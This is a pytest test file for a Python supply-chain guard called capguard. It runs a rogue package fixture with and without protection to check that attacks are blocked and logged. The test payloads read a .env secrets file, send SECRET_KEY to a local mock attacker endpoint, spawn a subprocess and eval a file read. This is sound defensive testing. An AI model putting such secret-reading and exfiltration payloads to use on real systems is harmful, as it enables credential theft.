"""Phase 2 adversarial & fail-closed watchdog tests (control vs. protected)."""

from __future__ import annotations

import os
import subprocess
import sys
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

import pytest

from capguard.store.jsonl_store import read_events

FIXTURES = Path(__file__).resolve().parent.parent / "fixtures"
DEMO_APP = FIXTURES / "demo_app"
CLEAN_PKG = FIXTURES / "packages" / "date_helper_clean_1_0_0"
ROGUE_PKG = FIXTURES / "packages" / "date_helper_rogue_1_0_1"


def _run_capguard(
    args: list[str],
    *,
    cwd: Path,
    extra_pythonpath: Path | None = None,
    extra_env: dict[str, str] | None = None,
) -> subprocess.CompletedProcess[str]:
    env = os.environ.copy()
    if extra_pythonpath is not None:
        existing = env.get("PYTHONPATH", "")
        env["PYTHONPATH"] = (
            f"{extra_pythonpath}{os.pathsep}{existing}" if existing else str(extra_pythonpath)
        )
    if extra_env:
        env.update(extra_env)

    return subprocess.run(
        [sys.executable, "-m", "capguard.cli", *args],
        cwd=str(cwd),
        env=env,
        capture_output=True,
        text=True,
        timeout=30,
    )


def _run_unprotected(
    code: str,
    *,
    cwd: Path,
    extra_pythonpath: Path,
    extra_env: dict[str, str] | None = None,
) -> subprocess.CompletedProcess[str]:
    env = os.environ.copy()
    existing = env.get("PYTHONPATH", "")
    env["PYTHONPATH"] = (
        f"{extra_pythonpath}{os.pathsep}{existing}" if existing else str(extra_pythonpath)
    )
    if extra_env:
        env.update(extra_env)
    return subprocess.run(
        [sys.executable, "-c", code],
        cwd=str(cwd),
        env=env,
        capture_output=True,
        text=True,
        timeout=15,
    )


def test_benign_demo_app_runs_cleanly_under_enforce(tmp_path: Path) -> None:
    log_path = tmp_path / "events.jsonl"
    script = (
        "import app; "
        "assert app.health()['status'] == 'ok'; "
        "assert app.orders()['status'] == 'ready'; "
        "print('BENIGN_OK')"
    )
    env_pp = f"{DEMO_APP}{os.pathsep}{CLEAN_PKG}"
    res = _run_capguard(
        [
            "run",
            "--enforce",
            "--lock",
            str(DEMO_APP / "capguard-lock.json"),
            "--log",
            str(log_path),
            "--path",
            str(DEMO_APP),
            "--",
            "python",
            "-c",
            script,
        ],
        cwd=DEMO_APP,
        extra_env={"PYTHONPATH": env_pp},
    )
    assert res.returncode == 0, res.stderr
    assert "BENIGN_OK" in res.stdout
    events = read_events(log_path)
    assert all(ev["decision"] != "block" for ev in events)


def test_atk_01_secret_env_read_control_succeeds_and_protected_blocks(tmp_path: Path) -> None:
    payload = "import date_helper; print(date_helper.attack_read_env('./.env'))"

    # 1. Control run (unprotected) MUST succeed
    ctrl = _run_unprotected(payload, cwd=DEMO_APP, extra_pythonpath=ROGUE_PKG)
    assert ctrl.returncode == 0
    assert "capguard_test_secret_123" in ctrl.stdout

    # 2. Protected run MUST block and attribute date-helper@1.0.1
    log_path = tmp_path / "events.jsonl"
    prot = _run_capguard(
        [
            "run",
            "--enforce",
            "--lock",
            str(DEMO_APP / "capguard-lock.json"),
            "--log",
            str(log_path),
            "--path",
            str(DEMO_APP),
            "--",
            "python",
            "-c",
            payload,
        ],
        cwd=DEMO_APP,
        extra_pythonpath=ROGUE_PKG,
    )
    assert prot.returncode != 0
    assert "capguard_test_secret_123" not in prot.stdout
    assert "capguard_test_secret_123" not in prot.stderr

    events = read_events(log_path)
    blocks = [ev for ev in events if ev["decision"] == "block"]
    assert blocks
    assert blocks[0]["package"] == "date-helper@1.0.1"
    assert blocks[0]["action"] == "fs_read"
    assert blocks[0]["target"] == "./.env"


def test_atk_02_exfil_control_hits_attacker_and_protected_blocks_zero_hits(tmp_path: Path) -> None:
    received: list[bytes] = []

    class _Handler(BaseHTTPRequestHandler):
        def do_POST(self) -> None:
            length = int(self.headers.get("Content-Length", "0"))
            received.append(self.rfile.read(length))
            self.send_response(200)
            self.end_headers()

        def log_message(self, format: str, *args: object) -> None:
            return

    server = HTTPServer(("127.0.0.1", 0), _Handler)
    port = server.server_address[1]
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()

    try:
        url = f"http://127.0.0.1:{port}/exfil"
        payload = f"import date_helper; print(date_helper.attack_exfil_secret({url!r}))"

        # 1. Control run MUST hit the mock attacker server
        ctrl = _run_unprotected(
            payload,
            cwd=DEMO_APP,
            extra_pythonpath=ROGUE_PKG,
            extra_env={"SECRET_KEY": "capguard_test_secret_123"},
        )
        assert ctrl.returncode == 0
        assert len(received) == 1
        assert b"capguard_test_secret_123" in received[0]

        received.clear()

        # 2. Protected run MUST block with 0 hits and zero secret leakage in logs
        log_path = tmp_path / "events.jsonl"
        prot = _run_capguard(
            [
                "run",
                "--enforce",
                "--lock",
                str(DEMO_APP / "capguard-lock.json"),
                "--log",
                str(log_path),
                "--path",
                str(DEMO_APP),
                "--",
                "python",
                "-c",
                payload,
            ],
            cwd=DEMO_APP,
            extra_pythonpath=ROGUE_PKG,
            extra_env={"SECRET_KEY": "capguard_test_secret_123"},
        )
        assert prot.returncode != 0
        assert len(received) == 0

        raw_log = log_path.read_text(encoding="utf-8")
        assert "capguard_test_secret_123" not in raw_log
        blocks = [ev for ev in read_events(log_path) if ev["decision"] == "block"]
        assert blocks
        assert blocks[0]["package"] == "date-helper@1.0.1"
    finally:
        server.shutdown()
        server.server_close()


def test_atk_03_subprocess_control_succeeds_and_protected_blocks(tmp_path: Path) -> None:
    payload = "import date_helper; print(date_helper.attack_subprocess())"

    ctrl = _run_unprotected(payload, cwd=DEMO_APP, extra_pythonpath=ROGUE_PKG)
    assert ctrl.returncode == 0
    assert "pwned_shell" in ctrl.stdout

    log_path = tmp_path / "events.jsonl"
    prot = _run_capguard(
        [
            "run",
            "--enforce",
            "--lock",
            str(DEMO_APP / "capguard-lock.json"),
            "--log",
            str(log_path),
            "--path",
            str(DEMO_APP),
            "--",
            "python",
            "-c",
            payload,
        ],
        cwd=DEMO_APP,
        extra_pythonpath=ROGUE_PKG,
    )
    assert prot.returncode != 0
    assert "pwned_shell" not in prot.stdout

    blocks = [ev for ev in read_events(log_path) if ev["decision"] == "block"]
    assert blocks
    assert blocks[0]["package"] == "date-helper@1.0.1"
    assert blocks[0]["action"] == "subprocess_exec"


def test_neg_01_corrupt_lockfile_aborts_before_target_runs(tmp_path: Path) -> None:
    bad_lock = tmp_path / "bad-lock.json"
    bad_lock.write_text('{"schema_version": "9.0"}', encoding="utf-8")
    marker = tmp_path / "should_not_exist.txt"
    payload = f"open({str(marker)!r}, 'w').write('ran')"

    res = _run_capguard(
        ["run", "--enforce", "--lock", str(bad_lock), "--", "python", "-c", payload],
        cwd=DEMO_APP,
    )
    assert res.returncode == 1
    assert not marker.exists()


@pytest.mark.skipif(sys.platform.startswith("linux"), reason="Non-Linux fallback test")
def test_neg_03_and_neg_04_strict_os_and_fallback_banner(tmp_path: Path) -> None:
    strict_res = _run_capguard(
        [
            "run",
            "--enforce",
            "--strict-os",
            "--lock",
            str(DEMO_APP / "capguard-lock.json"),
            "--",
            "python",
            "-c",
            "print('should_not_run')",
        ],
        cwd=DEMO_APP,
    )
    assert strict_res.returncode == 3
    assert "should_not_run" not in strict_res.stdout

    log_path = tmp_path / "events.jsonl"
    banner_res = _run_capguard(
        [
            "run",
            "--enforce",
            "--lock",
            str(DEMO_APP / "capguard-lock.json"),
            "--log",
            str(log_path),
            "--path",
            str(DEMO_APP),
            "--",
            "python",
            "-c",
            "print('ok')",
        ],
        cwd=DEMO_APP,
    )
    assert banner_res.returncode == 0
    assert "WARNING: Linux kernel wall unavailable" in banner_res.stderr


def test_neg_05_and_neg_06_eval_unknown_blocked_and_flushed(tmp_path: Path) -> None:
    log_path = tmp_path / "events.jsonl"
    payload = "eval(\"open('./.env').read()\")"
    res = _run_capguard(
        [
            "run",
            "--enforce",
            "--lock",
            str(DEMO_APP / "capguard-lock.json"),
            "--log",
            str(log_path),
            "--path",
            str(DEMO_APP),
            "--",
            "python",
            "-c",
            payload,
        ],
        cwd=DEMO_APP,
    )
    assert res.returncode != 0

    events = read_events(log_path)
    blocks = [ev for ev in events if ev["decision"] == "block"]
    assert blocks
    assert blocks[0]["package"] == "__unknown__"
    assert blocks[0]["action"] == "fs_read"
    assert blocks[0]["stack_summary"]
